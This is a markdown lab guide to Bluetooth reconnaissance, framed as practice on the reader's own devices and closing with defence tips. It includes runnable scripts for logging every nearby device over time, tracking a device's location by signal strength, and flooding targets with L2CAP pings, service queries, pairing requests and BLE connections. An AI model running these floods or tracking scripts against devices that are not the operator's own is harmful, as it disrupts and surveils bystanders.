# Bluetooth Recon & Attacks — Local Lab

## Overview

Bluetooth has a 30-100m range and exposes device name, class, services, and sometimes MAC address. This lab covers scanning, enumeration, service discovery, and basic attacks against your **own devices**.

**WARNING: Only scan your own devices. Scanning others without consent is illegal in most jurisdictions.**

---

## 1. Check Bluetooth Hardware

```bash
# List Bluetooth adapters
hciconfig -a
# or
bluetoothctl show

# Check if adapter is up
sudo hciconfig hci0 up
```

If no adapter is listed, install a USB Bluetooth dongle (CSR 4.0 or higher, ~$10).

### Install tools

```bash
sudo apt install -y bluez bluez-tools bluetooth blueman rfkill
sudo apt install -y libbluetooth-dev
pip install pybluez
```

---

## 2. Discoverable vs Non-Discoverable

```bash
# Make your phone discoverable
# Android: Settings → Bluetooth → Make device visible
# iOS: Settings → Bluetooth (stays visible for 3 minutes)

# Set your Linux adapter as discoverable
bluetoothctl power on
bluetoothctl discoverable on
bluetoothctl pairable on
```

---

## 3. Scanning for Devices

### Simple scan

```bash
hcitool scan
```

Shows device name and MAC address.

### More detailed scan (class of device)

```bash
hcitool inq
```

Shows MAC, clock offset, and class (phone, computer, headset, etc.)

### Continuous scan with bluetoothctl

```bash
bluetoothctl
# Inside bluetoothctl:
scan on
# Wait for devices to appear
devices
# Make note of device MAC addresses
scan off
```

### Over-time reconnaissance

```bash
#!/bin/bash
# Log all bluetooth devices seen over time
while true; do
    TIMESTAMP=$(date +"%Y-%m-%d %H:%M:%S")
    DEVICES=$(hcitool scan 2>/dev/null | grep -v "^Scanning")
    if [ -n "$DEVICES" ]; then
        echo "[$TIMESTAMP] $DEVICES" >> bt-scan-log.txt
    fi
    sleep 30
done
```

---

## 4. Service Discovery

### Enumerate all services on a device

```bash
sdptool browse AA:BB:CC:DD:EE:FF
```

This shows every Bluetooth profile the device supports:
- HSP (Headset Profile)
- HFP (Hands-Free)
- A2DP (Audio streaming)
- OPP (Object Push — file transfer)
- FTP (File Transfer Profile)
- PAN (Personal Area Networking)
- HID (Human Interface Device — keyboards, mice)
- SPP (Serial Port Profile)
- GATT (for BLE devices)

### Service search for specific profiles

```bash
# Search for Serial Port Profile
sdptool search --bdaddr AA:BB:CC:DD:EE:FF SPP

# Search for all UUIDs
sdptool records AA:BB:CC:DD:EE:FF
```

---

## 5. Bluetooth Low Energy (BLE) Recon

Modern devices use BLE for most operations.

### Install BLE tools

```bash
sudo apt install -y bluez-hcitool
pip install bleak
```

### BLE scan

```bash
sudo hcitool lescan --duplicates
```

### Detailed BLE advertisement data

```bash
# Using Python
python3 << 'EOF'
import asyncio
from bleak import BleakScanner

async def scan():
    devices = await BleakScanner.discover(timeout=10)
    for d in devices:
        print(f"Name: {d.name}")
        print(f"  MAC: {d.address}")
        print(f"  RSSI: {d.rssi} dBm")
        print(f"  Metadata: {d.metadata}")
        print("---")

asyncio.run(scan())
EOF
```

### BLE advertisement analysis

```bash
# Raw advertisement packets
sudo btmon -T
# In another terminal:
sudo hcitool lescan
```

---

## 6. Device Fingerprinting

### Identify device vendor by MAC

```bash
# First 3 bytes (OUI) identify the manufacturer
echo "AA:BB:CC:DD:EE:FF" | cut -d: -f1-3
# Look up at https://macaddress.io or
curl -s "https://api.macvendors.com/AA:BB:CC"
```

### Determine device type by class

From `hcitool inq` output, the class field encodes device type:

| Class | Type |
|---|---|
| 0x200404 | Smartphone |
| 0x000104 | Desktop computer |
| 0x000408 | Headset |
| 0x000500 | Keyboard |
| 0x000540 | Mouse |
| 0x100214 | Car hands-free |

---

## 7. Track Device Movement (RSSI Triangulation)

```bash
#!/bin/bash
# Track signal strength of a device over time
DEVICE="AA:BB:CC:DD:EE:FF"

while true; do
    RSSI=$(hcitool rssi $DEVICE 2>/dev/null | grep -oP '\-?\d+')
    if [ -n "$RSSI" ]; then
        echo "$(date +%s) $RSSI"
    fi
    sleep 1
done | tee bt-rssi.log
```

Walk around with your phone. Watch RSSI go up (closer) and down (farther). With 3+ adapters, you can triangulate position.

---

## 8. Bluetooth Attacks (on your own devices)

### BT Classic — Ping of Death (DoS)

```bash
# L2CAP ping flood
sudo l2ping -f -s 600 AA:BB:CC:DD:EE:FF
```

This floods the target with echo requests. Can crash some older Bluetooth stacks.

### BT Classic — Service discovery flood

```bash
# Repeated service discovery
while true; do
    sdptool browse AA:BB:CC:DD:EE:FF 2>/dev/null
done
```

### BT Classic — Pairing request flood

```bash
# Repeated pairing attempts
while true; do
    bluetoothctl pair AA:BB:CC:DD:EE:FF
    sleep 1
done
```

### BLE — Connection flood

```bash
python3 << 'EOF'
import asyncio
from bleak import BleakClient

async def flood(addr):
    try:
        async with BleakClient(addr) as client:
            await client.disconnect()
    except:
        pass

async def main():
    addr = "AA:BB:CC:DD:EE:FF"
    tasks = [flood(addr) for _ in range(100)]
    await asyncio.gather(*tasks)

asyncio.run(main())
EOF
```

---

## 9. Extract Bluetooth Logs from Your Phone

### Android

```bash
# Via ADB (USB debugging enabled)
adb shell dumpsys bluetooth_manager

# Get list of paired devices
adb shell content query --uri content://settings/secure --where "name='bluetooth_devices'"

# Get Bluetooth MAC of phone
adb shell settings get secure bluetooth_address
```

### iOS

iOS restricts Bluetooth log access significantly. The best you can do is:

```bash
# Use Apple Configurator 2 or Xcode to pull system logs
```

---

## 10. Full Recon Script

```bash
#!/bin/bash
# Bluetooth recon on your own device

DEVICE=$1

if [ -z "$DEVICE" ]; then
    echo "Usage: $0 AA:BB:CC:DD:EE:FF"
    exit 1
fi

echo "=== Bluetooth Recon ==="
echo "Target: $DEVICE"
echo ""

# Vendor
VENDOR=$(curl -s "https://api.macvendors.com/$(echo $DEVICE | cut -d: -f1-3)")
echo "Vendor: $VENDOR"

# RSSI
echo "RSSI: $(hcitool rssi $DEVICE 2>/dev/null) dBm"

# Name
echo ""
echo "=== Device Name ==="
hcitool name $DEVICE

# Services
echo ""
echo "=== Services ==="
sdptool browse $DEVICE 2>/dev/null | grep -E "(Service Name|Service RecHandle|Protocol Descriptor|Channel)" | head -30

# BLE services
echo ""
echo "=== BLE Services ==="
sudo btmon -T &>/dev/null &
BTMON_PID=$!
sudo hcitool lescan --duplicates 2>/dev/null | grep -i "$(echo $DEVICE | tr '[:upper:]' '[:lower:]' | tr -d ':')" &
LESCAN_PID=$!
sleep 3
kill $BTMON_PID $LESCAN_PID 2>/dev/null

echo ""
echo "=== Recon Complete ==="
```

---

## Tools Summary

| Tool | Purpose |
|---|---|
| `hcitool` | Basic BT scanning, inquiry, name, RSSI |
| `sdptool` | Service discovery and browsing |
| `bluetoothctl` | Interactive control, pairing, scanning |
| `btmon` | Raw Bluetooth HCI packet monitoring |
| `bleak` | Python BLE library for scanning/connecting |
| `l2ping` | L2CAP ping (potential DoS) |
| `adb` | Extract Bluetooth data from Android |
| `macvendors.com` | Look up manufacturer by OUI |

---

## Defense Notes

- **Turn Bluetooth off** when not in use — it's the only bulletproof defense
- **Disable discoverable mode** — makes you invisible to scans (but existing paired devices still see you)
- **Don't pair with unknown devices** in public
- **Forget old pairings** — you might still be connected to devices you don't remember
- **Use Bluetooth 5.0+** — has better security (LE Secure Connections)
- **BLE devices broadcast** even when "not connected" — they're still advertising
- After the lab, check what services your own devices expose — you'll be surprised
